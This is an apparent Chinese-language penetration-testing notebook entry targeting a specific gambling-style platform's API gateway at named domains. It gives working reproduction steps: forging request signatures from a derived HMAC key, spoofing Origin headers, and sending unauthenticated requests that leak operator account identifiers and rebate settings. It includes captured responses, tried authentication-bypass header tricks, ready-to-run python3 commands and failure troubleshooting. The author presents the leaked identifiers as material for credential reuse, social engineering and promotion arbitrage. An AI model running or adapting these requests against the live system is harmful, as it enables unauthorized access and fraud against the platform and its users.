## 前置条件
- 无需任何账号/token/Cookie。需要可离线伪造的请求签名：复用 kb#510 的 sign.py（HMAC-SHA256，key = SHA256("comprehensive-next-api-request:guest")，签名 path 需带 /api 前缀，头：X-Request-Sign: 1 + x-ts(毫秒) + x-nonce(uuid) + x-signature）。
- 所有请求必须带 Origin（实测任意 mobile-32.* 或主站 cvj5hd.* 域名均可，不构成校验门槛）。
- API 域名取主站 check.json 解密出的 apiUrls 之一（本例 32-api3.fymjgr.cc，6 节点同后端同结论）。
- 打的是 API 网关（路径前缀 /api/...），不是 SPA 主站。

## 复现 1：代理面运营配置 + 总代账号标识（缺失鉴权）
GET /api/agent/Account/CustomerService HTTP/1.1
Host: 32-api3.fymjgr.cc
Origin: https://mobile-32.b4dm89.com
Referer: https://mobile-32.b4dm89.com/
User-Agent: <Chrome UA>
culture: zh-CN
X-Request-Sign: 1
x-ts: <当前毫秒时间戳>
x-nonce: <uuid>
x-signature: <sign.py 生成>

→ HTTP 200（而非 401）：
{"refreshTime":1794168376,"isSuccess":true,"errorCode":10000,"data":{"customerService":"https://www.baidu.com","desktopService":"https://www.baidu.com/","officiaUrl":"https://3p33.jp15akfjt.cc","accountId68":"484fo38a29","customerService68":"https://6868we.com/cn/,","discount":[{"configKeys":"M_Discount_68_NewAccount","configValues":"43g4alfa46","alias":"总代弹窗专用68/97账号"},{"configKeys":"M_Discount_68_RedEnvelope","configValues":"43g4alfa46","alias":"优惠活动的68帐号2"}],"consultBotId68":"46d9…4b63"}}

判据：HTTP 200 且 data 含 accountId68 / discount[].configValues / officiaUrl。
价值：accountId68=484fo38a29 与 43g4alfa46 是运营后台「总代弹窗专用68/97账号」标识（M_Discount_68_* 配置键），可作凭据复用/社工/活动套利素材；officiaUrl/customerService68/consultBotId68 为内部运营与客服资产。注意：会员面的 /Rec/Initialize/CustomerServiceVH（kb#522）不回 accountId68，本接口是代理面独有泄露点。

## 复现 2：代理返水配置结构（缺失鉴权）
POST /api/Rec/Vips/AgentBackList HTTP/1.1
Host: 32-api3.fymjgr.cc
Origin: https://mobile-32.b4dm89.com
Content-Type: application/json
X-Request-Sign: 1
x-ts/x-nonce/x-signature: <同上>

{}

→ HTTP 200：
{"isSuccess":true,"errorCode":10000,"data":{"popularizeUrl":"","registetCount":0,"dataList":[{"gameTypeId":1,"gameTypeName":"棋牌游戏","backRatio":0.0},{"gameTypeId":2,"gameTypeName":"彩票投注"},…共8类],"sumBetAmount":0}}

判据：data.dataList[] 含 gameTypeId/gameTypeName/backRatio。泄露代理后台返水比例结构与游戏分类，属代理侧运营数据。

## 鉴权对照（证明缺失鉴权而非公开设计）
同一后端（32-api3.fymjgr.cc/api）、同一 Origin、同一伪造签名链、无 Authorization：
- GET  /agent/Account/Info             → 401 空体
- GET  /agent/AgentWithdrawal/Balance  → 401 空体
- GET  /agent/AgentWithdrawal/GetBanks → 401 空体
- GET  /agent/Manage/DataList          → 401 空体
- GET  /agent/Manage/MyExtraInfo       → 401 空体
- GET  /agent/Home/MyTeam              → 401 空体
- GET  /agent/Bank/GetCards            → 401 空体
- GET  /agent/Common/GetAreas          → 401 空体
- POST /agent/Account/ChangePwdByUsed  → 401 空体
- POST /agent/Manage/Create            → 401 空体
- POST /no_such_path_zzz               → 404 空体（不存在路由的对照基线，证明上面的 200 是真实路由而非兜底响应）

→ 同命名空间 10 个接口强制 Bearer，唯 /agent/Account/CustomerService 与 /Rec/Vips/AgentBackList 完全不校验身份 ⇒ 鉴权白名单过宽。

## 401 绕过变体全阴（负面情报，别再走）
对 GET /agent/Account/Info 试过：X-Original-URL / X-Rewrite-URL 头、路径大小写 /agent/account/info、尾斜杠 /agent/Account/Info/、双斜杠、/api 前缀有无、HEAD 方法、加 query —— 全部仍 401/404/405，无一项放行。401 是真实鉴权层判定，不是可绕过的网关头解析。

## 边界（为什么按 info-leak 计、不升格账号接管）
43g4alfa46 未能端到端证明可登录：LoginVHBotion 有极验强校验，恒返「验证失败，请稍后重试」（同轮 fact 实测）。故定性为非预期信息泄露（medium），不升级为账号接管。

## 复现命令（probe.py = kb#510 签名逻辑封装 show(base,path,body,method,origin)）
python3 -c "import sys;sys.path.insert(0,'.');from probe import show;show('https://32-api3.fymjgr.cc/api','/agent/Account/CustomerService',None,'GET',origin='https://mobile-32.b4dm89.com')"
python3 -c "import sys;sys.path.insert(0,'.');from probe import show;show('https://32-api3.fymjgr.cc/api','/Rec/Vips/AgentBackList',{},'POST',origin='https://mobile-32.b4dm89.com')"

## 失败时的常见原因
- 缺 Origin 头 → 400「域名信息异常」；Origin 任意 mobile-32.* 即可，不必精确匹配主站域名。
- x-ts 时间戳漂移 / x-nonce 重复 → 签名校验失败（401 Missing API request signature 或 401 空体）。
- 签名 path 忘带 /api 前缀 → 签名不匹配。
- 打到 SPA 主站域名而非 API 网关 → 404（路径前缀必须是 /api/agent/... /api/Rec/...）。
- 不存在的路由 → 404 空体；被鉴权拦的路由 → 401 空体；只有白名单内路由才 200。